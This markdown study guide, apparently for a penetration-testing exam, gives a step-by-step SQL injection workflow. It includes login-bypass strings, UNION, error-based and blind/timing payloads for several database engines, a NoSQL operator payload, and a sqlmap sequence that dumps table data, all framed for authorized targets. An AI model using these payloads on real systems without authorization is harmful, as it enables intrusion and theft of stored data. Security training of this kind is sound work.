# 🧭 Draft 1 — SQLi Decision Cockpit

**Use:** follow the map, then open the matching station. `WSTG-INPV-05` · Authorized targets only.

## Flight plan

```text
SCOPE + BASELINE
       │
       ▼
 QUOTE + TRUE/FALSE ── login? ──► CHECK LOGIN
       │
       ├── visible marker ─────► UNION ─────┐
       ├── value in error ─────► ERROR ─────┤
       ├── reliable true/false ► BOOLEAN ───┼──► ANSWER + EVIDENCE
       ├── conditional delay ──► TIMING ────┤
       └── no signal ──────────► NEXT INPUT ┘
                                  ▲
                fingerprint / sqlmap when useful
```

🟩 Always · 🟨 Only when triggered · 🟥 Stop if unstable. Prioritize the question's input and extract only its answer; for a count, test all relevant inputs. An error, redirect or one delayed request is a lead, not proof.

**Convention:** samples append a suffix to the original value `1` in a single-quoted SQL context. For numeric inputs omit the leading quote; adjust quotes/parentheses to match the real query. `-- -` comments the remainder, including the space MySQL needs. Encode only the parameter value as required, once. `<REQ>`, `<PARAM>`, `<DB>`, `<SCHEMA>`, `<TABLE>`, `<COLUMN>`, `<KEY>` and `<OFFSET>` are placeholders, not literal shell arguments.

## 🟩 Station 1 · Set up and detect

1. From Phase 1, list GET/POST/JSON fields, login/search fields, cookies and headers. Send each relevant original request to Burp Repeater; save a baseline and copy its **clean Raw request**, with current session, into a separate file.
2. Change one value at a time; compare body, status, redirects and stable content:

```text
1'
1' AND '1'='1        true
1' AND '1'='2        false
1 AND 1=1            numeric true
1 AND 1=2            numeric false
```

3. Repeat and reverse promising true/false comparisons; use a different equivalent pair to exclude dynamic content. Try another quote or closing parenthesis if needed. No difference is inconclusive, not proof of safety.
4. On a login form, try these in the username, then password if appropriate; verify access to a protected page:

```text
' OR '1'='1'-- -
' OR 1=1-- -
admin'-- -
" OR "1"="1"-- -
```

These are shared patterns, not guaranteed bypasses. MySQL additionally accepts `#` as a comment; the other engines use `--`.

### Response → station

| What changed? | Meaning | Next |
|---|---|---|
| Quote caused a DB error | Candidate | Repeat controls; fingerprint below |
| True/false differ consistently | Boolean candidate | 🟨 Boolean or 🟩 sqlmap |
| UNION marker appears | Visible row channel | 🟨 UNION |
| Error includes a selected value | Error channel | 🟨 Error |
| Only conditional true delays | Possible timing channel | 🟨 Timing; repeat controls |
| Identical, generic error or `403` | Inconclusive / possible filtering | Troubleshooting, then next input |

## 🟩 Station 2 · Identify the engine

Use error text, corroborated boolean probes or sqlmap. Change `>0` to `=0` for a false control. Function overlap and permissions prevent any single probe from being conclusive.

| Engine | True predicate suffix | Version |
|---|---|---|
| MySQL/MariaDB | `' AND LENGTH(DATABASE())>0-- -` | `@@version` |
| SQL Server | `' AND LEN(DB_NAME())>0-- -` | `@@version` |
| PostgreSQL | `' AND LENGTH(current_database())>0-- -` | `version()` |
| Oracle | `' AND LENGTH(SYS_CONTEXT('USERENV','DB_NAME'))>0-- -` | `banner FROM v$version` |
| SQLite | `' AND LENGTH(sqlite_version())>0-- -` | `sqlite_version()` |

Fingerprinting can be skipped initially on a confirmed blind oracle: sqlmap can identify the DBMS. Oracle needs `FROM dual` for a table-less `SELECT`, not for an ordinary predicate.

## 🟨 Station 3 · UNION: visible row

1. Increment `ORDER BY` until the response changes; the previous number is a **candidate** count.
2. Send a matching number of `NULL`s. Replace each in turn with `'marker'`; only a rendered marker confirms a visible, text-compatible position. Try an invalid original value or false original condition if original rows hide it.

```text
' ORDER BY 1-- -
' UNION ALL SELECT NULL,NULL,NULL-- -
' UNION ALL SELECT NULL,NULL,NULL FROM dual-- -    Oracle
```

3. Examples below assume **three columns, second visible**; change all counts and positions. Add `' UNION ALL ` before each `SELECT` and `-- -` after it.

| Engine | Version `SELECT` | Current DB / schema `SELECT` |
|---|---|---|
| MySQL/MariaDB | `SELECT NULL,@@version,NULL` | `SELECT NULL,DATABASE(),NULL` |
| SQL Server | `SELECT NULL,@@version,NULL` | `SELECT NULL,DB_NAME(),NULL` |
| PostgreSQL | `SELECT NULL,version(),NULL` | `SELECT NULL,current_database(),NULL` |
| Oracle | `SELECT NULL,banner,NULL FROM v$version` | `SELECT NULL,SYS_CONTEXT('USERENV','DB_NAME'),NULL FROM dual` |
| SQLite | `SELECT NULL,sqlite_version(),NULL` | File-based; no equivalent server DB name |

| Engine | Tables `SELECT` | Columns `SELECT` |
|---|---|---|
| MySQL/MariaDB | `SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema=DATABASE()` | `SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_schema=DATABASE() AND table_name='<TABLE>'` |
| SQL Server / PostgreSQL | `SELECT NULL,table_name,NULL FROM information_schema.tables WHERE table_schema='<SCHEMA>'` | `SELECT NULL,column_name,NULL FROM information_schema.columns WHERE table_schema='<SCHEMA>' AND table_name='<TABLE>'` |
| Oracle | `SELECT NULL,table_name,NULL FROM all_tables WHERE owner='<SCHEMA>'` | `SELECT NULL,column_name,NULL FROM all_tab_columns WHERE owner='<SCHEMA>' AND table_name='<TABLE>'` |
| SQLite | `SELECT NULL,name,NULL FROM sqlite_master WHERE type='table'` | `SELECT NULL,name,NULL FROM pragma_table_info('<TABLE>')` |

For rows: `' UNION ALL SELECT NULL,<COLUMN>,NULL FROM <TABLE>-- -`. Qualify schema and cast incompatible values as needed. Oracle names are often uppercase; SQLite's table-valued pragma requires 3.16+. To find an ordinal column, order metadata by `ordinal_position` (information_schema), `column_id` (Oracle) or `cid` (SQLite); verify the requested position.

If only one row displays, replace the visible value with a scalar subquery ordered by a unique key; `<OFFSET>` is zero-based:

| Engine | Scalar expression |
|---|---|
| MySQL/MariaDB, PostgreSQL, SQLite | `(SELECT <COLUMN> FROM <TABLE> ORDER BY <KEY> LIMIT 1 OFFSET <OFFSET>)` |
| SQL Server, Oracle 12c+ | `(SELECT <COLUMN> FROM <TABLE> ORDER BY <KEY> OFFSET <OFFSET> ROWS FETCH NEXT 1 ROWS ONLY)` |

Example: `' UNION ALL SELECT NULL,<EXPRESSION>,NULL-- -`; add `FROM dual` before the comment for Oracle.

## 🟨 Station 4 · Error: value in response

```text
' AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -   MySQL/MariaDB
' AND 1=CONVERT(int,(SELECT @@version))-- -                  SQL Server
' AND 1=CAST((SELECT version()) AS int)-- -                  PostgreSQL
```

Replace the inner `SELECT` with a single-row, single-column query. XML functions may be unavailable; conversion must fail on the selected text. Oracle/SQLite have no portable value-bearing example here: use UNION, blind or sqlmap. For truncated data extract chunks with `SUBSTRING` (MySQL/SQL Server/PostgreSQL) or `SUBSTR` (Oracle/SQLite).

## 🟨 Station 5 · Blind: true/false or timing

**Boolean:** if the pair reliably differs, use sqlmap. If unavailable, insert a predicate below into `' AND (<PREDICATE>)-- -` and compare against known controls. Vary position and threshold to recover only the needed ASCII-compatible value.

| Engine | Example predicate |
|---|---|
| MySQL/MariaDB | `ASCII(SUBSTRING((SELECT DATABASE()),1,1))>77` |
| SQL Server | `ASCII(SUBSTRING((SELECT DB_NAME()),1,1))>77` |
| PostgreSQL | `ASCII(SUBSTRING((SELECT current_database()),1,1))>77` |
| Oracle | `ASCII(SUBSTR((SELECT SYS_CONTEXT('USERENV','DB_NAME') FROM dual),1,1))>77` |
| SQLite | `unicode(substr((SELECT sqlite_version()),1,1))>77` |

**Timing:** last resort only. Compare several baseline timings with repeated `1=1` and `1=2` controls; stop if unstable. SQL Server requires stacked queries; Oracle requires package access.

```text
' AND IF(1=1,SLEEP(3),0)=0-- -                                                MySQL/MariaDB
'; IF (1=1) WAITFOR DELAY '0:0:3'-- -                                          SQL Server
' AND (SELECT CASE WHEN (1=1) THEN (SELECT 1 FROM pg_sleep(3)) ELSE 1 END)=1-- -  PostgreSQL
' AND (CASE WHEN (1=1) THEN DBMS_PIPE.RECEIVE_MESSAGE('x',3) ELSE 1 END)=1-- -   Oracle
```

SQLite has no built-in sleep; do not generate load with expensive joins. If timing is the only oracle, `BEUQ` below cannot extract it: substitute a matching boolean predicate for `1=1` and infer a small required value manually, within the time budget. Do not run time-based sqlmap or bulk timing extraction on the exam network.

## 🟩 Station 6 · sqlmap handoff

Run one instance at a time. In Kali, define the command once; use your clean request and confirmed parameter. The proxy is optional and requires Burp listening.

```bash
mkdir -p recon
SQLMAP=(sqlmap -r "recon/req-name.txt" -p "<PARAM>" --batch --technique=BEUQ --risk=1 --threads=2 --proxy="http://127.0.0.1:8080")
"${SQLMAP[@]}" --level=1
"${SQLMAP[@]}" --banner --current-db
"${SQLMAP[@]}" --dbs
"${SQLMAP[@]}" -D "<DB>" --tables
"${SQLMAP[@]}" -D "<DB>" -T "<TABLE>" --columns
"${SQLMAP[@]}" -D "<DB>" -T "<TABLE>" -C "<COLUMN>" --dump --where="<condition>"
```

Run only the commands needed; omit `--where` if no specific row condition is known. DBMS support differs, particularly for file-based SQLite. `BEUQ` excludes time (`T`) **and stacked** (`S`, which can use delays), so it misses stacked-only findings. `--risk=1` is not a guarantee of harmlessness: stay in scope and avoid write operations. If needed, retry detection once at `--level=3 --risk=1`.

## 🟨 Station 7 · Special cases and close

- **NoSQL symptom:** MongoDB error or operator-bearing input → try a JSON field value `{"$ne":null}` in Repeater; verify actual access. JSON alone proves nothing; sqlmap is not a MongoDB tool.
- **Out-of-band:** only if permitted and other channels fail; confirm callback reachability first. See [study notes](<../📝 notes.md>).
- **Finish:** record endpoint, parameter, reproducible payload and control, engine if known, technique and exact answer. Copy clean requests and output to host storage; retest all relevant candidates for count questions.

## 🔧 Troubleshooting

| Symptom | Action |
|---|---|
| No signal | Check numeric/string/parentheses, encoding, other inputs and session; timing is a conditional last resort. |
| Unstable difference | Repeat controls; account for CSRF, caching, dynamic content and redirects. |
| Login redirects, no access | Request a protected page; a redirect or changed error alone is not bypass. |
| UNION count/marker fails | Recheck count, every text position, types and Oracle `FROM dual`; try a false original condition. |
| Missing data/schema | Check engine, schema/owner, case, permissions, single-row queries and pagination. |
| Error is generic/truncated | Generic `500` is not extraction; narrow the value or switch channels. |
| sqlmap misses/slow | Check clean request, `-p`, auth/CSRF and proxy; try level 3 once; stop if target lags. A miss does not negate manual evidence. |
| Timing varies | Compare repeated true/false and baseline timings; check engine, permissions and network noise. |
| `403` / reset | Inspect encoding and filtering; restore saved requests from host and refresh tokens. |

[Lite guide](<../🪶 phase-walkthrough-lite.md>) · [Cheatsheet](<../📜 cheatsheet.md>) · [Labs](<../🧪 LABS/SQLi.md>)
